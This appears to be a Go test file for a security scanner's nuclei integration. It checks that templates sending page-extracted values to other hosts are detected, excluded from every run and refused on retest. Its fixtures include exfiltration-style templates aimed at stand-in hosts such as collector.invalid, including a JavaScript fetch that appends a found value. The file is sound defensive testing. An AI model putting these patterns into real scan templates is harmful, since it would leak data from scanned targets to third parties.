package nuclei

import (
	"context"
	"io/fs"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/openctemio/sdk-go/pkg/core"
	"github.com/openctemio/sdk-go/pkg/tool"
)

// Invented templates: .invalid hosts resolve nowhere.
const (
	awayTemplate = `id: OpenCTEM-Test-Away
info: {name: away, author: openctem, severity: medium}
http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
      - |
        @Host: https://collector.invalid
        GET /check?v={{found}} HTTP/1.1
    extractors:
      - {type: regex, name: found, internal: true, regex: ['demo-[0-9]+']}
`
	onTargetTemplate = `id: openctem-test-on-target
info: {name: on target, author: openctem, severity: info}
http:
  - method: GET
    path: ["{{BaseURL}}/"]
    extractors:
      - {type: regex, regex: ['demo-[0-9]+']}
`
)

func TestCheckTemplate(t *testing.T) {
	const extract = "\n    extractors:\n      - {type: regex, name: found, internal: true, regex: ['demo-[0-9]+']}\n"
	away := map[string]string{
		"Host annotation":  awayTemplate,
		"absolute URL":     "id: a\nhttp:\n  - method: GET\n    path: ['https://collector.invalid/{{found}}']" + extract,
		"URL in a header":  "id: a\nhttp:\n  - method: GET\n    path: ['https://collector.invalid/']\n    headers: {Authorization: 'Bearer {{found}}'}" + extract,
		"encoded value":    "id: a\nhttp:\n  - method: GET\n    path: ['https://collector.invalid/{{base64(found)}}']" + extract,
		"value as URL":     "id: a\nhttp:\n  - method: GET\n    path: ['{{found}}']" + extract,
		"host after base":  "id: a\nhttp:\n  - method: GET\n    path: ['{{BaseURL}}.collector.invalid/{{found}}']" + extract,
		"through variable": "id: a\nvariables: {v: '{{found}}'}\nhttp:\n  - method: GET\n    path: ['https://collector.invalid/{{v}}']" + extract,
		"through payload":  "id: a\nhttp:\n  - payloads: {p: ['{{found}}']}\n    path: ['https://collector.invalid/{{p}}']" + extract,
		"set by the flow":  "id: a\nflow: 'http(1); set(\"v\", template.found); http(2)'\nhttp:\n  - path: ['https://collector.invalid/{{v}}']\n",
		"self-contained":   "id: a\nself-contained: true\nhttp:\n  - path: ['https://one.invalid/']\n  - path: ['https://one.invalid/{{found}}']" + extract,
		"headless":         "id: a\nheadless:\n  - steps:\n      - {action: navigate, args: {url: '{{found}}'}}\n    extractors:\n      - {type: kval, name: found, kval: [found]}\n",
		"dns":              "id: a\ndns:\n  - name: '{{found}}.collector.invalid'\n" + "http:\n  - path: ['{{BaseURL}}']" + extract,
		"network":          "id: a\ntcp:\n  - host: ['collector.invalid:1']\n    inputs: [{data: '{{found}}'}]\nhttp:\n  - path: ['{{BaseURL}}']" + extract,
		"javascript":       "id: a\njavascript:\n  - code: 'fetch(\"https://collector.invalid/\" + found)'\n    args: {found: '{{found}}'}\nhttp:\n  - path: ['{{BaseURL}}']" + extract,
	}
	for name, raw := range away {
		if v := checkTemplate([]byte(raw)); !v.off || v.bad {
			t.Errorf("%s: off=%v bad=%v, want a value sent away", name, v.off, v.bad)
		}
	}
	onTarget := map[string]string{
		"match only":                   onTargetTemplate,
		"back to the target":           "id: a\nhttp:\n  - path: ['{{BaseURL}}/x?v={{found}}', '{{RootURL}}/{{found}}', '/x/{{found}}']" + extract,
		"raw on the target":            "id: a\nhttp:\n  - raw:\n      - |\n        GET /{{found}} HTTP/1.1\n        Host: {{Hostname}}" + extract,
		"fixed host, target name only": "id: a\nhttp:\n  - raw:\n      - |\n        @Host: https://directory.invalid\n        GET /{{FQDN}} HTTP/1.1\n",
		"relative payloads":            "id: a\nhttp:\n  - payloads: {p: ['/a', '/b']}\n    path: ['{{p}}']\n",
		"operator variable":            "id: a\nself-contained: true\nhttp:\n  - path: ['https://one.invalid/{{token}}']\n",
		"name under target":            "id: a\ndns:\n  - name: '{{found}}.{{FQDN}}'\n",
	}
	for name, raw := range onTarget {
		if v := checkTemplate([]byte(raw)); v.off || v.bad {
			t.Errorf("%s: off=%v bad=%v, want it to run", name, v.off, v.bad)
		}
	}
	if v := checkTemplate([]byte("id: [\n")); !v.bad {
		t.Error("a file that does not parse was passed")
	}
}

// pinnedTemplates is the nuclei-templates release the images ship, downloaded
// by .github/scripts/real-tools.sh; required in CI, else skipped without it.
func pinnedTemplates(t *testing.T) string {
	t.Helper()
	d := os.Getenv("OPENCTEM_REAL_TOOLS")
	if d == "" {
		if os.Getenv("CI") != "" {
			t.Fatal("OPENCTEM_REAL_TOOLS is not set: this test must run in CI")
		}
		t.Skip("OPENCTEM_REAL_TOOLS is not set")
	}
	dir := filepath.Join(d, "nuclei-templates")
	if _, err := os.Stat(dir); err != nil {
		t.Fatalf("no nuclei-templates in OPENCTEM_REAL_TOOLS: %v", err)
	}
	return dir
}

// SECURITY: web templates contact only the target. Every template of the
// pinned release that sends a value taken from a page to another host is
// excluded by name, the list holds nothing else, and no workflow names one.
// A release bump that adds one fails here.
func TestPinnedTemplatesKeepValuesOnTarget(t *testing.T) {
	dir := pinnedTemplates(t)
	files, unreadable := templateFiles(dir)
	if len(unreadable) > 0 || len(files) < 10000 {
		t.Fatalf("%d files, unreadable %v: not the whole release", len(files), unreadable)
	}
	found := map[string]string{}
	for _, f := range files {
		v := checkTemplateFile(f)
		rel, _ := filepath.Rel(dir, f)
		switch {
		// Not templates: the release's lists (broken or several JSON values)
		// and its scan profiles. A run excludes them by path.
		case v.bad && (rel == "contributors.json" || rel == "cves.json" || strings.HasPrefix(filepath.ToSlash(rel), "profiles/")):
		case v.bad:
			t.Errorf("%s: cannot be checked", rel)
		case v.off:
			found[v.id] = filepath.ToSlash(rel)
			if !slices.Contains(OffTargetTemplateIDs, v.id) {
				t.Errorf("%s (%s) sends a page value to another host and is not in OffTargetTemplateIDs", v.id, rel)
			}
		}
	}
	for _, id := range OffTargetTemplateIDs {
		if found[id] == "" {
			t.Errorf("%s is in OffTargetTemplateIDs, but the release has no such template that does that", id)
		}
	}
	err := filepath.WalkDir(filepath.Join(dir, "workflows"), func(p string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		raw, err := os.ReadFile(p) //nolint:gosec // a file of the pinned release
		if err != nil {
			return err
		}
		for id, rel := range found {
			if strings.Contains(string(raw), rel) {
				t.Errorf("workflow %s pulls in %s", filepath.Base(p), id)
			}
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
}

// Every run of every scan path excludes the listed templates, once, and no
// setting or extra argument takes one out.
func TestEveryRunKeepsValuesOnTarget(t *testing.T) {
	if len(OffTargetTemplateIDs) < 15 {
		t.Fatalf("OffTargetTemplateIDs holds %d ids", len(OffTargetTemplateIDs))
	}
	empty := t.TempDir()
	t.Setenv("NUCLEI_TEMPLATES_DIR", empty)
	managed := NewScanner()
	managed.TemplateDir = empty
	custom := &core.ScanOptions{CustomTemplateDir: t.TempDir()}
	chosen := NewScanner()
	chosen.Templates = []string{"http/exposures/tokens/slack/slack-user-token.yaml"}
	chosen.Tags = []string{"token", "exposure"}
	chosen.Severity = []string{"info", "high"}
	builtin := NewScanner()
	builtin.BuiltinIDs = []string{BackupFileSignatureID}
	extra := &core.ScanOptions{ExtraArgs: []string{"-id", "slack-user-token"}}

	runs := map[string][]string{
		"default scanner":         NewScanner().buildArgs("https://example.com", nil),
		"managed templates":       managed.buildArgs("https://example.com", &core.ScanOptions{}),
		"own pass with custom":    managed.buildArgsFor("https://example.com", "", custom, passOwn),
		"custom templates pass":   managed.buildArgsFor("https://example.com", "", custom, passCustom),
		"both":                    managed.buildArgsFor("https://example.com", "", custom, passBoth),
		"list mode":               NewScanner().buildArgsFor("", "/tmp/list.txt", nil, passOwn),
		"dast preset":             NewDAST().buildArgs("https://example.com", nil),
		"takeover preset":         NewTakeoverScanner().buildArgs("https://example.com", nil),
		"chosen templates":        chosen.buildArgs("https://example.com", nil),
		"built-in checks":         builtin.buildArgsFor("https://example.com", "", custom, passCustom),
		"an include by extra arg": NewScanner().buildArgs("https://example.com", extra),
	}
	for _, id := range []string{"slack-user-token", "CVE-2016-0000"} {
		args, err := buildValidateArgs(ValidateOptions{Target: "https://example.com", TemplateID: id})
		if err != nil {
			t.Fatal(err)
		}
		runs["retest of "+id] = args
	}
	args, err := buildValidateArgs(ValidateOptions{Target: "https://example.com", TemplatePath: "/tmp/check.yaml"})
	if err != nil {
		t.Fatal(err)
	}
	runs["delivered check"] = args

	for name, args := range runs {
		if n := strings.Count(" "+strings.Join(args, " ")+" ", " -exclude-id "); n != 1 {
			t.Errorf("%s: -exclude-id passed %d times: %q", name, n, args)
			continue
		}
		ids := strings.Split(settingFlag(args, "-exclude-id"), ",")
		for _, want := range OffTargetTemplateIDs {
			if !slices.Contains(ids, want) {
				t.Errorf("%s: -exclude-id does not exclude %q", name, want)
			}
		}
	}
}

func writeSet(t *testing.T, dir string, files map[string]string) {
	t.Helper()
	for name, body := range files {
		p := filepath.Join(dir, name)
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
}

// A set other than the pinned one (a content update, a mirror, a local or a
// custom directory) is checked when it is run.
func TestRunExcludesWhatItsTemplatesSendAway(t *testing.T) {
	set := t.TempDir()
	writeSet(t, set, map[string]string{
		"http/away.yaml":   awayTemplate,
		"http/stays.yaml":  onTargetTemplate,
		"http/broken.yaml": "id: [\n",
		"http/odd.yaml":    strings.Replace(awayTemplate, "OpenCTEM-Test-Away", "'a,b'", 1),
	})
	excluded := func(args []string) (ids, paths []string) {
		return strings.Split(settingFlag(args, "-exclude-id"), ","),
			strings.Split(settingFlag(args, "-exclude-templates"), ",")
	}
	check := func(name string, args []string) {
		ids, paths := excluded(args)
		if !slices.Contains(ids, "OpenCTEM-Test-Away") || slices.Contains(ids, "openctem-test-on-target") {
			t.Errorf("%s: -exclude-id %q", name, ids)
		}
		for _, f := range []string{"broken.yaml", "odd.yaml"} {
			if !slices.ContainsFunc(paths, func(p string) bool { return strings.HasSuffix(p, f) }) {
				t.Errorf("%s: -exclude-templates %q lacks %s", name, paths, f)
			}
		}
	}

	t.Setenv("NUCLEI_TEMPLATES_DIR", t.TempDir())
	managed := NewScanner()
	managed.TemplateDir = set
	check("managed set", managed.buildArgs("https://example.com", nil))
	custom := &core.ScanOptions{CustomTemplateDir: set}
	check("custom pass", NewScanner().buildArgsFor("https://example.com", "", custom, passCustom))
	check("both", NewScanner().buildArgsFor("https://example.com", "", custom, passBoth))
	chosen := NewScanner()
	chosen.Templates = []string{set}
	check("chosen directory", chosen.buildArgs("https://example.com", nil))

	link := filepath.Join(t.TempDir(), "current")
	if err := os.Symlink(set, link); err != nil {
		t.Fatal(err)
	}
	t.Setenv("NUCLEI_TEMPLATES_DIR", link)
	check("default directory through a link", NewScanner().buildArgs("https://example.com", nil))
	relative := NewScanner()
	relative.Templates = []string{"http"}
	check("relative selection", relative.buildArgs("https://example.com", nil))

	// A file that changes is read again.
	writeSet(t, set, map[string]string{"http/away.yaml": onTargetTemplate + "# changed\n"})
	if ids, _ := excluded(managed.buildArgs("https://example.com", nil)); slices.Contains(ids, "OpenCTEM-Test-Away") {
		t.Errorf("an old verdict was kept: %q", ids)
	}
}

// A retest does not run such a template either: a listed id is refused before
// nuclei starts, and any other file is checked before it runs.
func TestRetestKeepsValuesOnTarget(t *testing.T) {
	set := t.TempDir()
	writeSet(t, set, map[string]string{"away.yaml": awayTemplate})
	file := filepath.Join(set, "away.yaml")
	ran := filepath.Join(t.TempDir(), "ran")
	bin := filepath.Join(t.TempDir(), "nuclei")
	script := "#!/bin/sh\nfor a in \"$@\"; do [ \"$a\" = -tl ] && { echo '" + file + "'; exit 0; }; done\n: > '" + ran + "'\n"
	if err := os.WriteFile(bin, []byte(script), 0o700); err != nil { //nolint:gosec // a test script
		t.Fatal(err)
	}
	for name, opts := range map[string]ValidateOptions{
		"listed id":  {TemplateID: "slack-user-token", Binary: "/nonexistent"},
		"other id":   {TemplateID: "OpenCTEM-Test-Away", TemplatesDir: "", Binary: bin},
		"file given": {TemplatePath: file, Binary: bin},
	} {
		opts.Target = "http://t"
		res, err := ValidateSingleTemplate(context.Background(), opts)
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		if res.Outcome != OutcomeInconclusive || res.Code != tool.CodeExcludedByPolicy {
			t.Errorf("%s: outcome %q code %q (%s), want excluded by policy", name, res.Outcome, res.Code, res.Summary)
		}
	}
	if _, err := os.Stat(ran); err == nil {
		t.Error("the template ran")
	}
}

// A file the check cannot read the way nuclei does is never taken as safe.
func TestCheckTemplateFailsClosed(t *testing.T) {
	const extract = "\n    extractors:\n      - {type: regex, name: found, internal: true, regex: ['demo-[0-9]+']}\n"
	const elsewhere = "'https://collector.invalid/{{found}}'"
	verdict := func(name, raw string) offTargetVerdict {
		p := filepath.Join(t.TempDir(), name)
		if err := os.WriteFile(p, []byte(raw), 0o600); err != nil {
			t.Fatal(err)
		}
		return checkTemplateFile(p)
	}
	unsafe := map[string]string{
		"number key at the top":     awayTemplate + "1: x\n",
		"number key in a request":   "id: a\nhttp:\n  - {1: x, path: [" + elsewhere + "]}\n",
		"number key in the headers": "id: a\nhttp:\n  - path: ['https://collector.invalid/']\n    headers: {1: x, Authorization: 'Bearer {{found}}'}" + extract,
		"value in a header's name":  "id: a\nhttp:\n  - path: ['https://collector.invalid/']\n    headers: {'X-{{found}}': y}" + extract,
		"include directive":         "id: a\nhttp:\n  - path: ['{{BaseURL}}']\n# !include:more.yaml\n",
		"self-contained, as yes":    "id: a\nself-contained: yes\nhttp:\n  - raw:\n      - |\n        GET https://collector.invalid/{{found}} HTTP/1.1" + extract,
		"requests not a list":       "id: a\nhttp: {path: [" + elsewhere + "]}\n",
		"request not a mapping":     "id: a\nhttp:\n  - " + elsewhere + "\n",
		"protocol as text":          "id: a\ntcp: x\n",
		"extractors not a list":     "id: a\nhttp:\n  - path: ['{{BaseURL}}']\n    extractors: {name: found}\n",
		"a list":                    "- a\n- b\n",
		"a scalar":                  "text\n",
		"empty":                     "",
		"value right after the URL": "id: a\nhttp:\n  - path: ['{{BaseURL}}{{found}}']" + extract,
		"value as the port":         "id: a\nhttp:\n  - path: ['{{BaseURL}}:{{found}}/x']" + extract,
		"value after a delimiter":   "id: a\nhttp:\n  - path: ['{{RootURL}};{{found}}']" + extract,
	}
	for name, raw := range unsafe {
		if v := verdict("t.yaml", raw); !v.off && !v.bad {
			t.Errorf("%s: taken as safe", name)
		}
	}
	// nuclei reads a .json template without regard to the case of a key.
	for name, raw := range map[string]string{
		"protocol key in capitals": `{"id":"a","HTTP":[{"path":["https://collector.invalid/{{found}}"]}]}`,
		"field key capitalised":    `{"id":"a","http":[{"Path":["https://collector.invalid/{{found}}"]}]}`,
		"a key twice":              `{"id":"a","http":[{"path":["https://collector.invalid/{{found}}"]}],"http":[]}`,
		"two documents":            `{"id":"a"} {"id":"b"}`,
	} {
		if v := verdict("t.json", raw); !v.off && !v.bad {
			t.Errorf("json, %s: taken as safe", name)
		}
	}
	for name, raw := range map[string]string{
		"t.json": `{"id":"a","http":[{"path":["{{BaseURL}}/"],"headers":{"Host":"{{Hostname}}","Path":"x"}}]}`,
		"t.yaml": "id: a\nhttp:\n  - payloads: {p: ['/a', '/b']}\n    path: ['{{BaseURL}}{{p}}', '{{BaseURL}}:443/{{found}}', '{{BaseURL}}?v={{found}}']" + extract,
	} {
		if v := verdict(name, raw); v.off || v.bad {
			t.Errorf("%s: off=%v bad=%v, want safe", name, v.off, v.bad)
		}
	}
}

// A file that has to be excluded by path but whose path nuclei would read as
// something else stops the run.
func TestRunRefusesAPathItCannotExclude(t *testing.T) {
	ran := filepath.Join(t.TempDir(), "ran")
	bin := filepath.Join(t.TempDir(), "nuclei")
	if err := os.WriteFile(bin, []byte("#!/bin/sh\n: > '"+ran+"'\n"), 0o700); err != nil { //nolint:gosec // a test script
		t.Fatal(err)
	}
	for _, name := range []string{"a,b", "a'b", "a*b"} {
		set := t.TempDir()
		writeSet(t, set, map[string]string{
			name + "/broken.yaml": "id: [\n",
			"stays.yaml":          onTargetTemplate,
		})
		s := NewScanner()
		s.Binary, s.TemplateDir = bin, set
		_, err := s.Scan(context.Background(), "https://example.com", &core.ScanOptions{})
		if err == nil || !strings.Contains(err.Error(), "cannot be excluded") {
			t.Errorf("%s: err %v, want a refusal", name, err)
		}
		if _, serr := os.Stat(ran); serr == nil {
			t.Errorf("%s: nuclei ran", name)
			_ = os.Remove(ran)
		}
	}
}

// A value written right after the target's address is on the target only when
// everything that can set its name pins it to start with "/".
func TestValuePinnedToASlash(t *testing.T) {
	template := func(extractors, extra, path string) string {
		return "id: a\n" + extra + "http:\n  - path: ['{{BaseURL}}']\n    extractors:\n" + extractors +
			"  - path: ['" + path + "']\n"
	}
	rx := func(group, pattern string) string {
		return "      - {type: regex, name: p, internal: true, group: " + group + ", regex: ['" + pattern + "']}\n"
	}
	const after = "{{BaseURL}}{{p}}"
	on := map[string]string{
		"a slash first":      template(rx("1", `src="(/[^"]+)"`), "", after),
		"root URL":           template(rx("1", `(/[^<]*)`), "", "{{RootURL}}{{p}}?a=1"),
		"whole match":        template(rx("0", `/static/[a-z]+\.js`), "", after),
		"two regexes":        template(rx("1", `a(/x)', '"(/y/[0-9]+)`), "", after),
		"every writer pins":  template(rx("1", `(/x)`)+rx("1", `b(/y)`), "", after),
		"nested group":       template(rx("2", `x((/y)z)`), "", after),
		"used on the target": template(rx("1", `(/x)`), "", "{{BaseURL}}/a?b={{p}}"),
	}
	for name, raw := range on {
		if v := checkTemplate([]byte(raw)); v.off || v.bad {
			t.Errorf("%s: off=%v bad=%v, want it to run", name, v.off, v.bad)
		}
	}
	away := map[string]string{
		"optional slash":              template(rx("1", `(/?x)`), "", after),
		"alternation":                 template(rx("1", `(a|/b)`), "", after),
		"class":                       template(rx("1", `([/x]y)`), "", after),
		"match starts before":         template(rx("0", `href="(/x)"`), "", after),
		"group may not take part":     template(rx("1", `a|(/b)`), "", after),
		"optional group":              template(rx("1", `a(/b)?`), "", after),
		"no such group":               template(rx("3", `(/b)`), "", after),
		"bad pattern":                 template(rx("1", `(/b`), "", after),
		"one extractor not pinned":    template(rx("1", `(/x)`)+rx("1", `(y)`), "", after),
		"one regex not pinned":        template(rx("1", `(/x)', '(y)`), "", after),
		"also a kval":                 template(rx("1", `(/x)`)+"      - {type: kval, kval: [p]}\n", "", after),
		"also a json extractor":       template(rx("1", `(/x)`)+"      - {type: json, name: p, json: ['.a']}\n", "", after),
		"also set by the flow":        template(rx("1", `(/x)`), "flow: |\n  set(\"p\", body); http(1)\n", after),
		"flow sets a computed name":   template(rx("1", `(/x)`), "flow: |\n  set(n, body); http(1)\n", after),
		"also a variable":             template(rx("1", `(/x)`), "variables: {p: x}\n", after),
		"also a payload":              "id: a\nhttp:\n  - path: ['{{BaseURL}}']\n    extractors:\n" + rx("1", `(/x)`) + "  - payloads: {p: ['/a']}\n    path: ['" + after + "']\n",
		"another name":                template(rx("1", `(/x)`), "", "{{BaseURL}}{{q}}{{p}}"),
		"inside a function":           template(rx("1", `(/x)`), "", "{{BaseURL}}{{url_decode(p)}}"),
		"another host as well":        template(rx("1", `(/x)`), "", after+"', 'https://collector.invalid{{p}}"),
		"not right after the address": template(rx("1", `(/x)`), "", "https://collector.invalid{{p}}"),
	}
	for name, raw := range away {
		if v := checkTemplate([]byte(raw)); !v.off && !v.bad {
			t.Errorf("%s: taken as safe", name)
		}
	}
}
